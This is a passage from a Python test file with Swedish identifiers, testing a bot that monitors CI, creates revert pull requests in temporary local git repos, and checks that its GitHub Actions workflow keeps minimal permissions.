        gh = FakeGitHub(checks=GRONA + [{"id": 30, "name": "rapportera", "status": "completed", "conclusion": "failure"}])
        z = FakeZeus()
        am.bevaka(gh, gh, z, None, self.lage(), NU)
        self.assertEqual(z.anrop, [("main_ci", 41, "gron", None, "")])

    def test_ingen_ci_pa_main_pausar_efter_tva_timmar(self):
        gh, z = FakeGitHub(checks=[]), FakeZeus()
        am.bevaka(gh, gh, z, None, self.lage(30), NU)
        self.assertEqual(z.anrop, [])
        am.bevaka(gh, gh, z, None, self.lage(121), NU)
        self.assertEqual(z.anrop[0][:4], ("main_ci", 41, "saknas", None))

    def test_avbrutet_beslut_rapporteras_eller_atergar(self):
        b = {"id": 42, "pr_nummer": 551, "fraga": "f1", "order_id": ORDER, "granskad_head": R, "head_sha": R}
        lage = {"beslutade": [b], "bevaka": []}
        gh, z = FakeGitHub(pr(merged=True, state="closed", merge_commit_sha=MERGE)), FakeZeus()
        am.stada(gh, z, lage)
        self.assertEqual(z.namn(), ["mergad", "sjalv_mergad", "verkstall"])
        gh, z = FakeGitHub(pr()), FakeZeus()
        am.stada(gh, z, lage)
        self.assertEqual(z.namn(), ["atergang"])

    def test_fore_236_gors_ingenting(self):
        z = FakeZeus(lage=None)
        z._lage = None
        gh = FakeGitHub()
        self.assertEqual(am.kor(gh, gh, z, None, NU), 0)
        self.assertEqual((gh.anrop, z.anrop), ([], []))

    def test_kor_hela_vagen(self):
        gh, z = FakeGitHub(), FakeZeus()
        skriv = FakeGitHub()
        self.assertEqual(am.kor(gh, skriv, z, None, NU), 0)
        self.assertEqual(len(skriv.puts()), 1)


def _git(cwd, *args):
    env = dict(os.environ, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM="1", GIT_AUTHOR_NAME="t",
               GIT_AUTHOR_EMAIL="t@t", GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@t")
    return subprocess.run(["git", *args], cwd=cwd, env=env, check=True, capture_output=True, text=True).stdout.strip()


@unittest.skipUnless(shutil.which("git"), "git krävs")
class Revert(unittest.TestCase):
    """Revert-PR:en är en ny commit ovanpå main på en ny gren; main och historiken rörs aldrig."""

    def setUp(self):
        self.tmp = os.path.realpath(tempfile.mkdtemp(prefix="zeus-test-revert-"))
        self.addCleanup(shutil.rmtree, self.tmp, True)
        self.origin = os.path.join(self.tmp, "origin.git")
        dev = os.path.join(self.tmp, "dev")
        work = os.path.join(self.tmp, "work")
        _git(self.tmp, "init", "--bare", "-q", "-b", "main", self.origin)
        _git(self.tmp, "clone", "-q", self.origin, dev)
        _git(dev, "checkout", "-q", "-b", "main")
        Path(dev, "a.txt").write_text("1\n", encoding="utf-8")
        _git(dev, "add", "-A")
        _git(dev, "commit", "-q", "-m", "start")
        Path(dev, "a.txt").write_text("2\n", encoding="utf-8")
        _git(dev, "commit", "-q", "-am", "squash av #551")
        self.merge = _git(dev, "rev-parse", "HEAD")
        Path(dev, "b.txt").write_text("b\n", encoding="utf-8")
        _git(dev, "add", "-A")
        _git(dev, "commit", "-q", "-m", "senare på main")
        self.main = _git(dev, "rev-parse", "HEAD")
        _git(dev, "push", "-q", "origin", "main")
        _git(self.tmp, "clone", "-q", self.origin, work)
        self.dev = dev
        self.gren = v.Gren(work, self.origin)

    def test_revert_pr_ar_en_ny_commit_ovanpa_main(self):
        skriv = FakeGitHub()
        nr = am.skapa_revert(self.gren, skriv, 551, self.merge)
        self.assertEqual(nr, 777)
        gren = "zeus/revert-551-" + self.merge[:8]
        ny = _git(self.origin, "rev-parse", "refs/heads/" + gren)
        self.assertEqual(_git(self.origin, "rev-parse", "%s^" % ny), self.main)
        self.assertEqual(_git(self.origin, "rev-parse", "refs/heads/main"), self.main, "main rördes")
        self.assertEqual(_git(self.origin, "show", "%s:a.txt" % ny), "1")
        self.assertEqual(_git(self.origin, "show", "%s:b.txt" % ny), "b")
        post = [a for a in skriv.anrop if a[0] == "POST"][0]
        self.assertEqual((post[2]["head"], post[2]["base"]), (gren, "main"))
        # En gren som redan finns rörs aldrig.
        with self.assertRaises(v.Avvikelse):
            am.skapa_revert(self.gren, skriv, 551, self.merge)

    def test_revert_med_konflikt_ger_avvikelse_och_ingen_push(self):
        Path(self.dev, "a.txt").write_text("3\n", encoding="utf-8")
        _git(self.dev, "commit", "-q", "-am", "ändrar samma rad")
        _git(self.dev, "push", "-q", "origin", "main")
        with self.assertRaises(v.Avvikelse):
            am.skapa_revert(self.gren, FakeGitHub(), 551, self.merge)
        self.assertEqual(_git(self.origin, "branch", "--list", "zeus/revert-*"), "")

    def test_sha_som_inte_finns_pa_main(self):
        with self.assertRaises(v.Avvikelse):
            am.skapa_revert(self.gren, FakeGitHub(), 551, "f" * 40)


class Workflow(unittest.TestCase):
    def setUp(self):
        self.wf = (REPO / ".github" / "workflows" / "zeus-agarbeslut.yml").read_text(encoding="utf-8")

    def test_schema_utlosare_och_ratt_ordning(self):
        self.assertIn("- cron: '*/10 * * * *'", self.wf)
        self.assertRegex(self.wf, r"check_suite:\n    types: \[completed\]")
        self.assertIn("workflows: ['Kontrakt']", self.wf)
        auto = self.wf.index("python3 scripts/auto_merge.py")
        verk = self.wf.index("python3 scripts/agarbeslut_verkstall.py")
        self.assertLess(auto, verk)
        self.assertIn("if: ${{ !cancelled() }}", self.wf[auto:verk])

    def test_minimala_rattigheter_och_concurrency(self):
        perms = re.search(r"^permissions:\n((?:  .*\n)+)", self.wf, re.M).group(1)
        self.assertEqual(perms, "  contents: write\n  pull-requests: write\n  checks: read\n")
        self.assertRegex(self.wf, r"concurrency:\n  group: zeus-agarbeslut\n  cancel-in-progress: false")
        self.assertIn("if: github.ref == 'refs/heads/main'", self.wf)
        self.assertIn("persist-credentials: false", self.wf)
        self.assertNotIn("pull_request_target", self.wf)


if __name__ == "__main__":
    unittest.main()
